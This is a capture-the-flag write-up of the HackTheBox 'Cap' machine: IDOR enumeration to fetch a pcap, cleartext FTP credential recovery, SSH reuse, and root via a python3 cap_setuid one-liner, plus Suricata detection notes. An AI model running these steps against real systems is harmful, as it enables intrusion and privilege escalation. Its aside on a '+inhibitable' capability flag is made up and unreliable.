# Cap — HackTheBox

| Field | Value |
|---|---|
| Platform | HackTheBox |
| Difficulty | Easy |
| Category | Web → Linux PE |
| Date solved | 2024-08-12 |
| Time spent | ~1.5h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

We'd just covered Wireshark in the KPI club's networking-fundamentals refresher, and I wanted to use it on something that wasn't my own loopback or a sample pcap from a textbook. Cap is the canonical "find creds in a pcap" box — easy and well-loved, and I'd been seeing other students mention it in Discord — so I picked it for the Sunday afternoon.

Two things I expected to learn going in:
1. How to read a pcap quickly under time pressure (I'd only ever done it leisurely).
2. Linux capabilities. I'd half-read about them but never actually exploited one. The box's name was a strong hint that capabilities would be the PE.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-cap 10.10.10.245
```

Three services:

```
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    gunicorn
| http-title: Security Dashboard
```

Port 80 is interesting — gunicorn, a Python WSGI server. Browsed to it: a "Security Dashboard" site for what's pitched as a network admin tool. Logged-in as `nathan` already (no auth wall), with menu items for IP config, network status, pcap downloads.

The pcap-download page is what mattered. The URL pattern was telling:

```
http://10.10.10.245/data/12
http://10.10.10.245/data/11
http://10.10.10.245/data/10
...
```

Each `/data/N` shows a "session" page with a download link to a `.pcap`. Numeric, sequential, no auth check on the path. Classic insecure-direct-object-reference (IDOR) shape.

I started decrementing manually:

```bash
for n in 12 11 10 9 8 7 6 5 4 3 2 1 0; do
  echo "=== $n ==="
  curl -sI "http://10.10.10.245/data/$n" | head -1
done
```

`/data/0` returned 200 — the oldest captured session. Downloaded the pcap from there:

```bash
wget http://10.10.10.245/data/0/download -O 0.pcap
```

Reasonable bet that session 0 was the first one, possibly created by an admin with FTP creds in cleartext.

## Foothold — pcap → cleartext FTP credentials

Why FTP credentials in cleartext are everyone's first target: classical FTP transmits authentication on the control channel as plain ASCII commands. The `USER` and `PASS` commands are sent in the clear, separately, with the password as the second argument to `PASS`. Anyone with packet-capture access between client and server reads them off as easily as opening a text file. (The data channel is a separate connection and is also unencrypted in plain FTP.) FTPS — implicit TLS on port 990 or explicit TLS via `AUTH TLS` on 21 — fixes this; SFTP (which is actually SSH-File-Transfer, not FTP-over-SSL) avoids the question entirely. None of those are in use here.

Open the pcap in Wireshark, filter `ftp`:

```
17  10.0.0.1 → 10.0.0.245 FTP  Request: USER nathan
21  10.0.0.245 → 10.0.0.1 FTP  Response: 331 Please specify the password.
24  10.0.0.1 → 10.0.0.245 FTP  Request: PASS Buck3tH4TF0RM3!
27  10.0.0.245 → 10.0.0.1 FTP  Response: 230 Login successful.
```

(Approximate — I didn't keep the pcap.)

`nathan : Buck3tH4TF0RM3!` from the `USER` and `PASS` commands. Right Click → Follow → TCP Stream confirms the same thing more readably.

SSH login:

```bash
ssh nathan@10.10.10.245
nathan@10.10.10.245's password: Buck3tH4TF0RM3!
```

```
nathan@cap:~$ id
uid=1001(nathan) gid=1001(nathan) groups=1001(nathan)
nathan@cap:~$ cat user.txt
<flag>
```

Creds reused between FTP and SSH — also a textbook lapse. I noted it for SOC context: should be detection-rule territory ("user X authenticated to FTP and SSH within N seconds with same credential" → look for compromise). Probably overkill in most environments, but useful for thinking about lateral-movement signals.

## Privilege escalation — Linux capabilities

`sudo -l` was empty — no sudoers entries for `nathan`. I went straight to capabilities, given the box's name:

```bash
nathan@cap:~$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
```

`/usr/bin/python3.8 = cap_setuid+eip` is the key. A short conceptual aside on what that means:

Linux **capabilities** split the historical "all-or-nothing" root power into discrete primitives — about 40 of them, things like `CAP_NET_RAW` (raw sockets), `CAP_DAC_OVERRIDE` (bypass DAC permission checks), `CAP_SYS_ADMIN` (the over-broad one that's basically root), `CAP_SETUID` (call `setuid(2)` to switch to any UID). The intent was to tighten privilege so a binary that needs (say) raw sockets doesn't also get full filesystem-write power.

Capability flags: **e**ffective, **i**nheritable, **p**ermitted, **+i**nhibitable. The string `cap_setuid+eip` means setuid is permitted, inheritable, and effective for the binary at exec time. So when `python3` runs, it can call `setuid(0)` and become root — even though it was launched by an unprivileged user.

The exploit:

```bash
nathan@cap:~$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
```

```
root@cap:/home/nathan# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
root@cap:/home/nathan# cat /root/root.txt
<flag>
```

The `-p` on `bash` keeps the effective UID; without it, bash drops privileges back. (Worth remembering: many shells drop privileges on launch unless you ask them not to.)

## What I learned

**1. Linux capabilities are a quiet PE path that often slips past sudoers-only enumeration habits.** I'd been used to running `sudo -l` and `find / -perm -4000 2>/dev/null` (SUID binaries) as the standard PE checks. Adding `getcap -r / 2>/dev/null` to that checklist took me one box. Capabilities don't show up in either of those previous commands — they're stored as extended attributes on the binary, separate from the SUID bit. For our SOC detection thinking: any non-default binary with `cap_setuid`, `cap_dac_override`, `cap_sys_admin`, or `cap_sys_ptrace` should fire a hardening alert. (Also worth noting `cap_net_admin` for binaries that aren't network management tools.)

**2. FTP-cleartext-creds are still in production, more than I'd expected.** The blue-team take-away is the Suricata rule shape:

```
alert tcp any any -> $HOME_NET 21 (msg:"FTP cleartext PASS observed";
  flow:established,to_server; content:"PASS "; depth:5;
  classtype:policy-violation; sid:9001100; rev:1;)
```

Every FTP authentication will fire this — which is the point. Use it as a policy alert, not a triage queue. Helps surface forgotten FTP services in environments that thought they'd already migrated.

## Things I tried that didn't work

- **Spent the first 15 minutes running `find / -perm -4000`** before remembering capabilities live in xattrs, not in the SUID bit. Old habit, new lesson — `getcap` is now in my standard PE checklist.
- **Got distracted trying to upload a webshell to the `/data/N` endpoint** thinking it might be a file-upload due to its `data` prefix. It's not — it's just a numeric route serving stored pcap files. Wasted maybe 20 minutes there before stepping back.
- **Briefly considered FTP brute-force on the credentials before checking `/data/0`.** Would've worked eventually but the pcap path is two orders of magnitude cheaper.

## References

- GTFOBins for python3 capability abuse: <https://gtfobins.github.io/gtfobins/python/> (the Capabilities tab specifically).
- Linux `capabilities(7)` man page is the authoritative source for which capability does what — worth re-reading once.
- Wireshark's "Follow TCP Stream" is the right shortcut for clear-text protocols. `tshark -r file.pcap -Y ftp -T fields -e ftp.request.command -e ftp.request.arg` is the CLI equivalent.

Easy box, high lesson density. The "Cap" name and the capability angle made it a good first capabilities-PE example.
